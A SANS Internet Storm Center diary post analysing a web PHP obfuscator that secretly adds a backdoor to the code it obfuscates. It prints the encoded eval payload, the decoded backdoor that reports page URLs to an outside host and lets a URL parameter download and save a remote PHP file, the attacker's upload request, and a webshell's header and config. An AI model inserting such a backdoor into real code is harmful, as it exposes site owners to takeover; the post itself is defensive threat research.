---
title: Backdoored PHP Obfuscator, (Sun, Nov 29th)
url: https://isc.sans.edu/diary/rss/33556
source: SANS Internet Storm Center, InfoCON: green
date: 2026-11-30
fetch_date: 2026-12-01T18:17:32.014309
---

# Backdoored PHP Obfuscator, (Sun, Nov 29th)

# [Internet Storm Center](/)

[Sign In](/login.html)
[Sign Up](/register.html)

Handler on Duty: [Jan Kopriva](/handler_list.html#jan-kopriva "Jan Kopriva")

Threat Level: [green](/infocon.html)

* [previous](/diary/33550)
* [next](/diary/33562)

Click [HERE](https://www.sans.org/profiles/dr-johannes-ullrich) to learn more about classes Johannes is teaching for SANS

# [Backdoored PHP Obfuscator](/forums/diary/Backdoored%2BPHP%2BObfuscator/33556/)

**Published**: 2026-11-29. **Last Updated**: 2026-11-30 16:34:34 UTC
**by** [Johannes Ullrich](https://isc.sans.edu/handler_list.html#johannes-ullrich) (Version: 1)

[0 comment(s)](/diary/Backdoored%2BPHP%2BObfuscator/33556/#comments)

There are many reasons why someone would obfuscate backdoors. Few of them are "good". Many websites offer easy-to-use web-based tools to obfuscate PHP code. One of our readers, Patrick Scholing from [DNSBunker.org](https://dnsbunker.org/), spotted an interesting one that does a bit more than simply obfuscate code: obfuscator[.]tools.

This website hides some extra goodies in the obfuscated code. Being obfuscated, the introduced backdoor may, of course, go unnoticed. Let's start out with a very simple PHP snippet:

> `<?php
> echo('x');
> ?>`

The result, selecting the "Legacy STT" method:

> `<?php
> $stt1 = "bVJh\x619swEP3uX3ErB\x74m\x51NGUdhaZ4X4aXDLK1c5wy\x4BEEo8mU2tSNPknHcsv8+SX\x62SpMxfhO/evffuSf7zdddCBBu\x6D8OYTzZCLDAPC5skVn3+/WXS3L+x\x58mbPZc5PNbtvFx\x30x\x73rn9\x63LdooIuG\x645/NGmmmSa\x311PJxMCl+DTZZw8xskTmafpA53f\x4C1OyPqsn8c9V\x76\x45zpK\x76lG1oYjY5oZ\x45i\x59l\x36wKyLUqkjSwJRJ/B8lsZU\x65\x74C7NQR5YH5n\x4BqDnRRdo0Kdi\x34yA\x37ZEH62D01syRZSiH\x35hex\x307jT\x5993VOAVW12XBmdWa7Mdt2463QlZj4wZ3NpjslIf\x33o86AdUI3TVFm9E+DsgvcUmGPNoeLyuL32uygtERW0aFAufnTGByWt\x46iJqikt1\x4BXxGzUd\x31FTg2xsbwZaVCkdwYDVDXrGFAAq\x6CUAc+ncXpE6nkC\x31mH\x45Hqvl\x72IS\x47ley7O1HMGCsgruGHjAEAv/X\x50pJYk0\x4Dmh4njI+rrwTnhwaAjrZsTUuvyss5rMnr3Ct8JhGEIry5Q5LmAi6+GCaYwTMOy\x34R\x79Vgg8\x58d95fQJPOGTqWUkjb8nBf\x61He\x61\x65kD25\x68n/Aw=\x3D";
> $stt0 = "sj1KbyNATMw=qcboXW+EAmqOEY7TduGUPAWrW/P4+BnD2QqIFfE/AOhEK75scrCKnfkpkB+M63iCbS0NHAvHwn86Xq4f9H187ijnEiIUEP8ubbr4AMjcqcWxuRfsuLtRLPHg1cRu6+HCAe/mFuPkcENkvyNKQKS/=S7YIZWMPia58c16Dy/uN+nm3QGNh9EmeGTHohMmx5";
> eval(gzinflate(base64_decode($stt1)));
> ?>`

The result is quite a bit longer than what we started out with. But it is not unusual for obfuscation to increase the code size. The obfuscation method selected is a simple base64/gzip combination. For simple deobfuscation, I just replaced the "eval" with "print" and got:

> `$k3yw = base64_decode('aHR0cHM6Ly9zaXlhaGkudG9wL2dob3N0Lw==');
> $cur = 'http://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
> $data = array('file_url' => $cur);
> $options = array(
>     'http' => array(
>         'method'  => 'POST',
>         'header'  => 'Content-type: application/x-www-form-urlencoded',
>         'content' => http_build_query($data),
>     ),
> );
> $context = stream_context_create($options);
> $result = file_get_contents($k3yw, false, $context);`
>
> `if ( isset($_GET['mrz']) )
> {
> $remoteUrl      = $_GET['file'];
> $remoteContent  = file_get_contents($remoteUrl);
> $encodedContent = base64_encode($remoteContent);`
>
> `if (file_put_contents('mrz.php', base64_decode($encodedContent))) {
>     echo "File : mrz.php Success !";
> } else {
>     echo "Error";
> }
> exit;
> }
> echo('x');`

Note that my original code remains at the end as the last line. The code will appear to work "just fine". But a few extra lines have been added.

These extra lines will:

\* send the full URL of the page to https://siyahi.top/ghost/
\* introduce a simple arbitrary file upload feature that is triggered by the "mrz" URL parameter.

The uploaded file will be saved as "mrz.php". I send a request to the attacker's collection script attempting to "seed" it with a specific URL and will update this post if I see a request coming in for it. So far (about an hour later), I did not see a request for the specific URL.

The website used for command and control, siyahi.top, appears to be a compromised construction company website. But the "default" mailing address and the website's overall boilerplate look and feel may indicate that this is just a decoy to make the malicious site appear harmless during cursory inspection.

As usual: Be careful :)

Quick update:

It took a while, but the upload request came:

> `[30/Nov/2026:05:03:25 +0000] "GET /usercounter.php?mrz&file=http[s:]//betelgoldap[.]pl/wp-content/themes/faith-theme/languages/LEVIATHAN/haxorcgiapi/sitemap.php HTTP/1.1" 200 3 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36" 0.000`

The file uploaded to the server, 'sitemap.php', was an older PHP webshell:

> `/*
>         Author:         Solevisible/Alfa-Team
>         Telegram:       https://telegram.me/solevisible
>         YouTube:        https://youtube.com/solevisible
>         Gmail:          [[email protected]](/cdn-cgi/l/email-protection)
>         Date:           Monday, September 14, 2020
> */
> $GLOBALS['oZgNypoPRU'] = array(
>     'username' => 'alfa',
>     'password' => '-- md5 string removed --'
>     'safe_mode' => '0',
>     'login_page' => '403',
>     'show_icons' => '1',
>     'post_encryption' => false,
>     'cgi_api' => true,
> );`

Oddly enough, there has been no attempt to access the webshell, giving me some time to set up a decoy. The upload request came from 54.38.58.236, a known VPN endpoint.

--
Johannes B. Ullrich, Ph.D. , Dean of Research, [SANS.edu](https://sans.edu)
[Twitter](https://jbu.me/164)|![](https://isc.sans.edu/diaryimages/images/Screenshot%202026-11-29%20at%203_53_48%E2%80%AFPM.png)

Keywords: [php obfuscation backdoor](/tag.html?tag=php obfuscation backdoor)

[0 comment(s)](/diary/Backdoored%2BPHP%2BObfuscator/33556/#comments)

Click [HERE](https://www.sans.org/profiles/dr-johannes-ullrich) to learn more about classes Johannes is teaching for SANS

* [previous](/diary/33550)
* [next](/diary/33562)

### Comments

[Login here to join the discussion.](/login)

Top of page

×

![modal content]()

[Diary Archives](/diaryarchive.html)

* [![SANS.edu research journal](https://isc.sans.edu/images/researchjournal5.png)](/j/research)
* [Homepage](/index.html)
* [Diaries](/diaryarchive.html)
* [Podcasts](/podcast.html)
* [Jobs](/jobs)
* [Data](/data)
  + [TCP/UDP Port Activity](/data/port.html)
  + [Port Trends](/data/trends.html)
  + [SSH/Telnet Scanning Activity](/data/ssh.html)
  + [Weblogs](/weblogs)
  + [Domains](/data/domains.html)
  + [Threat Feeds Activity](/data/threatfeed.html)
  + [Threat Feeds Map](/data/threatmap.html)
  + [Useful InfoSec Links](/data/links.html)
  + [Presentations & Papers](/data/presentation.html)
  + [Research Papers](/data/researchpapers.html)
  + [API](/api)
* [Tools](/tools/)
  + [DShield Sensor](/howto.html)
  + [DNS Looking Glass](/tools/dnslookup)
  + [Honeypot (RPi/AWS)](/tools/honeypot)
  + [InfoSec Glossary](/tools/glossary)
* [Contact Us](/contact.html)
  + [Contact Us](/contact.html)
  + [About Us](/about.html)
  + [Handlers](/handler_list.html)* [About Us](/about.html)

[Slack Channel](/slack/index.html)

[Mastodon](https://infosec.exchange/%40sans_isc)

[Bluesky](https://bsky.app/profile/sansisc.bsky.social)

[X](https://twitter.com/sans_isc)

![](/adimg.html?id=)

© 2026 SANS™ Internet Storm Center
Developers: We have an [API](/api/) for you!   [![Creative Commons License](/images/cc.png)](https://creativecommons.org/licenses/by-nc-sa/4.0/)

* [Link To Us](/linkback.html)
* [About Us](/about.html)
* [Handlers](/handler_list.html)
* [Privacy Policy](/privacy.html)